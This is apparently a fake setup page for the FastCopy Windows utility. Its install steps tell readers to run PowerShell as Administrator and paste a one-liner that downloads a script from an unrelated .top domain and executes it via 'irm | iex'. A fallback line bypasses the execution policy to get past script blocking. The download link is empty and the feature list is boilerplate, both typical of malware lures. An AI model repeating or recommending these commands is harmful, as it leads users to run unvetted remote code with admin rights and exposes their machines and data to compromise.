# FastCopy Windows Setup Notes

**Download:** [Get Windows installer →]()

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://holymodos.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://holymodos.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core FastCopy features on Windows desktop
- Install and configure FastCopy for daily use
- Import, edit, and export with FastCopy tools
- Tune settings and profiles inside FastCopy
- Integrate FastCopy into your existing workflow

## License

MIT. See `LICENSE.txt`.
